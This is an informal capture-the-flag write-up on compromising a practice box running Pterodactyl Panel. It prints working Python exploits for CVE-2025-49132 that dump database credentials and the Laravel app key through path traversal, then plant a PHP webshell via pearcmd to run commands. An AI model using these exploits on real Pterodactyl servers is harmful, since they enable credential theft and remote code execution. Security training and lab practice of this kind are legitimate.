The website looks like minecraft server page. 
Looking at the website we see that they have a changelog made:
```
MonitorLand - CHANGELOG.txt
======================================

Version 1.20.X

[Added] Main Website Deployment
--------------------------------
- Deployed the primary landing site for MonitorLand.
- Implemented homepage, and link for Minecraft server.
- Integrated site styling and dark-mode as primary.

[Linked] Subdomain Configuration
--------------------------------
- Added DNS and reverse proxy routing for play.pterodactyl.htb.
- Configured NGINX virtual host for subdomain forwarding.

[Installed] Pterodactyl Panel v1.11.10
--------------------------------------
- Installed Pterodactyl Panel.
- Configured environment:
  - PHP with required extensions.
  - MariaDB 11.8.3 backend.

[Enhanced] PHP Capabilities
-------------------------------------
- Enabled PHP-FPM for smoother website handling on all domains.
- Enabled PHP-PEAR for PHP package management.
- Added temporary PHP debugging via phpinfo()

```

So notes to take are:
    -It runs on PHP
    - Runs on MariaDB version 11.8.3
    - USes pterodactyl panel v1.11.10
    - Configured NGINX virtual host for subdomain forwarding
    - and a DNS and reverse proxy routing for play.pterodactyl.htb

Searching up these versions we find that pterodactyl panel v1.11.10 has a RCE vulnerbility posted on exploit-db :D Though i doubt they would make it this easy...

Running a nmap scan on the host:
```bash
PORT     STATE  SERVICE    VERSION
22/tcp   open   ssh        OpenSSH 9.6 (protocol 2.0)
80/tcp   open   http       nginx 1.21.5
443/tcp  closed https
8080/tcp closed http-proxy
```


Reading the RCE:
```python
# Exploit Title: Pterodactyl Panel 1.11.11 - Remote Code Execution (RCE)
# Date: 22/06/2025
# Exploit Author: Zen-kun04
# Vendor Homepage: https://pterodactyl.io/
# Software Link: https://github.com/pterodactyl/panel
# Version: < 1.11.11
# Tested on: Ubuntu 22.04.5 LTS
# CVE: CVE-2025-49132


import requests
import json
import argparse
import colorama
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

arg_parser = argparse.ArgumentParser(
    description="Check if the target is vulnerable to CVE-2025-49132.")
arg_parser.add_argument("target", help="The target URL")
args = arg_parser.parse_args()

try:
    target = args.target.strip() + '/' if not args.target.strip().endswith('/') else args.target.strip()
    r = requests.get(f"{target}locales/locale.json?locale=../../../pterodactyl&namespace=config/database", allow_redirects=True, timeout=5, verify=False)
    if r.status_code == 200 and "pterodactyl" in r.text.lower():
        try:
            raw_data = r.json()
            data = {
                "success": True,
                "host": raw_data["../../../pterodactyl"]["config/database"]["connections"]["mysql"].get("host", "N/A"),
                "port": raw_data["../../../pterodactyl"]["config/database"]["connections"]["mysql"].get("port", "N/A"),
                "database": raw_data["../../../pterodactyl"]["config/database"]["connections"]["mysql"].get("database", "N/A"),
                "username": raw_data["../../../pterodactyl"]["config/database"]["connections"]["mysql"].get("username", "N/A"),
                "password": raw_data["../../../pterodactyl"]["config/database"]["connections"]["mysql"].get("password", "N/A")
            }
            print(f"{colorama.Fore.LIGHTGREEN_EX}{target} => {data['username']}:{data['password']}@{data['host']}:{data['port']}/{data['database']}{colorama.Fore.RESET}")
        except json.JSONDecodeError:
            print(colorama.Fore.RED + "Not vulnerable" + colorama.Fore.RESET)
        except TypeError:
            print(colorama.Fore.YELLOW + "Vulnerable but no database" + colorama.Fore.RESET)
    else:
        print(colorama.Fore.RED + "Not vulnerable" + colorama.Fore.RESET)
except requests.RequestException as e:
    if "NameResolutionError" in str(e):
        print(colorama.Fore.RED + "Invalid target or unable to resolve domain" + colorama.Fore.RESET)
    else:
``` 

It does seem like we do require to access the panel login to even consder the RCE though... which is not accessible on this domain, maybe a subdomain tho.

```bash 
gobuster vhost -u http://pterodactyl.htb/ -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt --append-domain -t 500
===============================================================
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:             http://pterodactyl.htb/
[+] Method:          GET
[+] Threads:         500
[+] Wordlist:        /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt
[+] User Agent:      gobuster/3.6
[+] Timeout:         10s
[+] Append Domain:   true
===============================================================
Starting gobuster in VHOST enumeration mode
===============================================================
Found: panel.pterodactyl.htb Status: 200 [Size: 1897]
Progress: 19966 / 19967 (99.99%)
===============================================================
Finished
===============================================================
```
How nice we got a hit on a panel! after adding the new subdomain to /etc/hosts we see that it is infact running the RCE vulernable pterodactyl version :D

Reading the exploit we see that it dumps:
```bash
http://panel.pterodactyl.htb/ => pterodactyl:[Ill leave you the fun of finding it]@127.0.0.1:3306/panel
```
Nice since the exploit parses it has username:password@host:port:database
we now know that
username: ```pterodactyl```
password: ```[Ill leave you the fun of finding it]```

Nice, lets try and use them on the website login... didnt work unsurprisingly... thinking back to the exploit and after reading the perodactyl source code on github we see that we actually have an app that we can dump appkey for

Now let's dump the APP_KEY using the vulnerability:

```python
import requests
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

host = "http://panel.pterodactyl.htb/"
level = 3
path_key = "../" * level + "pterodactyl"
url = f"{host}locales/locale.json?locale={path_key}&namespace=config/app"

r = requests.get(url, verify=False)
data = r.json()
app_key = data[path_key]["config/app"]["key"]
print(f"APP_KEY: {app_key}")
```
Yay we got the Laravel app key! 
`APP_KEY: [Ill leave you the fun of finding it]`

Bigger question is what can we actually do with this RCE, i am sure I could copy someones work on github and skip some steps but theres no fun in that.
Thinking back we did see that this was using .php so my hypothesis as I am writing this is that if we can possilby also write using the RCE we found, then maybe we can upload a malicious .php to the server, and call it leading to a reverse shell, if not we still have the Laravel app key which is used for signing which will be our alternative approach if it doesnt come into handy after we get a reverse shell. Though one issue with this is that we gotta make this file in the url 0.0 so probably some clunky syntax >:(
Looking at the RCE further, the vulnerability allows us to exploit the PEAR configuration functionality. We can leverage the path traversal to write PHP code to an existing file by manipulating the locale parameter.

Here's the core exploitation approach:

```python
import requests
import subprocess
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

host = "http://panel.pterodactyl.htb/"
endpoint = f"{host}locales/locale.json"

pear_locales = [
    "../../../../../../usr/share/php/PEAR",
    "../../../../../../usr/share/php",
    "../../../../../../usr/local/lib/php",
]

success = False
for loc in pear_locales:
    shell_name = "cmdshell"
    shell_path = f"/tmp/{shell_name}.php"
    php_payload = "<?=system(hex2bin($_GET['c']))?>"
    write_url = (
        f"{endpoint}?+config-create+/"
        f"&locale={loc}"
        f"&namespace=pearcmd"
        f"&/{php_payload}+{shell_path}"
    )

    try:
        w = subprocess.run(
            ["curl", "-g", "-k", "-s", "--max-time", "10", write_url],
            capture_output=True,
            text=True,
            timeout=15,
        )
        print(f"[*] Write via {loc} -> curl exit {w.returncode}")
    except Exception as e:
        print(f"[!] Write error via {loc}: {e}")
        continue

    cmd_hex = "69643b77686f616d693b756e616d65202d61"  # id;whoami;uname -a
    trigger_params = {
        "locale": "../../../../../../tmp",
        "namespace": shell_name,
        "c": cmd_hex,
    }
    rx = requests.get(endpoint, params=trigger_params, verify=False, timeout=15)
    body = rx.text
    print(f"[*] Execute via {loc} -> {rx.status_code}")
    print(body)

    if "uid=" in body or "linux" in body.lower():
        print("[+] Confirmed: command execution works")
        success = True
        break

if not success:
    print("[!] I dont know :(")
```

YAY we got it, so now we just gotta make a RE using this, i will use a CLI reverse shell handler I half-made(AI did do alot of the heavy lifting, but it looks cool so either way)

I modified my script so it works for a Rev Shell, and yupp we got the user.txt file in /home/phileasfogg3/user.txt

Now for the part im the worst at... privilage escalation -.-
I will do that another time haha

